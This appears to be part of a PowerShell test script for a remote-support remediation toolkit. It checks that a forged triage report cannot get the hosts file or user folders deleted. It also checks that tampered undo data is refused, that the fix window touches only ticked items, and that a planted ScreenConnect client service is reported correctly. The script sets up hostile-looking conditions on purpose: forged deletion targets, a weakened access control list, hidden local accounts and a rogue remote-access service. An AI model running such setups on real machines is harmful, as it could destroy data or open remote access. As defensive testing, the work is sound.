$victim = "$env:USERPROFILE\Documents\letter.docx"; New-Item -ItemType Directory (Split-Path $victim) -Force | Out-Null; 'keep' | Set-Content $victim
Import-Module (Join-Path $root 'lib\RMMToolkit.Common.psm1') -DisableNameChecking
$fake = "$outRoot\FAKE_triage"; New-Item -ItemType Directory $fake | Out-Null
$targets = $victim, "$env:SystemRoot\System32\drivers\etc\hosts", 'C:\Users'
[pscustomobject]@{ Tool = 'Triage'; Computer = $env:COMPUTERNAME; Time = (Get-Date).AddMinutes(5).ToString('o'); DryRun = $false; Targets = @(); Findings = @($targets | ForEach-Object { [pscustomobject]@{ Severity = 'High'; Category = 'Hiding'; Title = $_; Fix = [pscustomobject]@{ Id = (Get-FixId 'File' $_); Kind = 'File'; Target = $_; Text = 'x'; On = $true } } }) } | ConvertTo-Json -Depth 5 | Set-Content "$fake\result.json" -Encoding UTF8
$x = Invoke-Toolkit 'RMM-Fix.ps1' "-Id $(@($targets | ForEach-Object { Get-FixId 'File' $_ }) -join ',') -Force"; & $log $x
Check ((Test-Path $victim) -and (Test-Path $hosts)) 'a forged report cannot have other files removed'
Remove-Item $fake -Recurse -Force

# Undo data that others can write to is not used
$c = Invoke-Toolkit 'RMM-Fix.ps1' "-Id $($ids['Task Manager blocked']) -Force"; & $log $c
& icacls.exe "$($c.Dir)\evidence\undo" /grant '*S-1-5-32-545:(OI)(CI)M' | Out-Null
$u = Invoke-Toolkit 'RMM-Fix.ps1' '-Undo -Force'; & $log $u
Check ($u.Exit -eq 14 -and -not (& $plants['Task Manager blocked'].There)) 'undo: data that others can change is refused'
& $set "$hku\$cv\Policies\System" DisableTaskMgr 1 DWord

# ---------------------------------------------------------------------------
# Once more through the window
# ---------------------------------------------------------------------------
$ui = Join-Path $env:TEMP 'rmmtk-fixwindow'; Remove-Item $ui -Recurse -Force -ErrorAction SilentlyContinue
$n = @($plants.Values | Where-Object { $_.Ticked -and -not $_.Final }).Count + [int]$defenderOff
Use-Window $ui {
    [void](& $wait 'Scan this PC' 20); & $click 'BtnMain'
    $title = & $wait 'Settings to put right' 180
    Check ((& $text 'BtnMain') -eq "Put right ($n items)") "window: ticks the $n clear ones ($title, $(& $text 'BtnMain'))"
    & $click 'BtnMain'; [void](& $answer 1)
    $title = & $wait 'Restart to finish|still there|Disconnect' 120
    Check ($title -match 'Restart to finish' -and (& $text 'TxtNet') -ne 'Offline') "window: fixed, no need to go offline ($title)"
    & $click 'BtnAlso'      # go on without a restart: check, scan, report
    $title = & $wait '^Check with|^No unwanted|^Action needed|still there|^Settings to' 240
    Check ($title -match '^Check with|^No unwanted|^Action needed') "window: checked and scanned again ($title)"
    $wrong = @($plants.Keys | Where-Object { -not $plants[$_].Final } | Where-Object { [bool](& $plants[$_].There) -eq $plants[$_].Ticked })
    Check ($wrong.Count -eq 0) "window: only the ticked ones were touched ($($wrong -join ', '))"
    & $click 'BtnUndo'; [void](& $answer 1)      # still there after the scan at the end
    for ($i = 0; $i -lt 180 -and -not ((& $text 'TxtShown') -match 'Undo'); $i++) { Start-Sleep -Milliseconds 500 }; $title = & $text 'TxtShown'
    Check (-not @(& $state $true -Undone)) "window: undone again ($title)"
}
# Leave the PC clean for whatever is tested on it next
foreach ($n in 'CodexSandboxOnline', 'openpgsvc') { Remove-LocalUser $n; Remove-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\SpecialAccounts\UserList' $n }
$c = Invoke-Toolkit 'RMM-Fix.ps1' "-Id $all -Force"; & $log $c
Check ($c.Exit -eq 0 -and -not @(& $state $false)) "at the end: everything is put right for good (exit $($c.Exit))"
if ($dns -and $byHand -eq '') { Set-DnsClientServerAddress -InterfaceIndex $nic.InterfaceIndex -ResetServerAddresses }
# ---------------------------------------------------------------------------
# The support company's own ScreenConnect client: old, and no longer starting by itself
# ---------------------------------------------------------------------------
$own = "${env:ProgramFiles(x86)}\ScreenConnect Client (00aa11bb22cc33dd)"; New-Item -ItemType Directory $own -Force | Out-Null
Add-Type -OutputType ConsoleApplication -OutputAssembly "$own\ScreenConnect.ClientService.exe" -TypeDefinition '[assembly: System.Reflection.AssemblyVersion("25.1.10.9197")] [assembly: System.Reflection.AssemblyProduct("ScreenConnect")] public class Own { public static void Main() { } }'
New-Service -Name 'ScreenConnect Client (00aa11bb22cc33dd)' -BinaryPathName "`"$own\ScreenConnect.ClientService.exe`" `"?e=Access&y=Guest&h=help.my-msp.test&p=443&s=11111111-2222-3333-4444-555555555555&k=BgIAAACkAABSU0ExAAgAAAEAAQD`"" -StartupType Manual | Out-Null
$mine = "$root\config\my-settings.json"; $had = if (Test-Path $mine) { [IO.File]::ReadAllText($mine) }
[IO.File]::WriteAllText($mine, '{ "trustedTenantHosts": [ "help.my-msp.test" ] }')
$t = Invoke-Toolkit 'RMM-Triage.ps1' ''
$sc = @($t.Result.Findings | Where-Object { $_.Category -eq 'ScreenConnect' } | ForEach-Object { "$($_.Severity) $($_.Title)" }); $sc | ForEach-Object { Write-Host "  $_" }
Check ("$sc" -match 'Info ScreenConnect connects to help\.my-msp\.test:443' -and "$sc" -match 'Medium Your own ScreenConnect client is version 25\.1\.10\.9197' -and "$sc" -match 'Low Your own ScreenConnect client no longer starts by itself') 'own client: trusted, but too old and switched off'
if ($null -ne $had) { [IO.File]::WriteAllText($mine, $had) } else { Remove-Item $mine }
& sc.exe delete 'ScreenConnect Client (00aa11bb22cc33dd)' | Out-Null; Remove-Item $own -Recurse -Force

Complete-Test
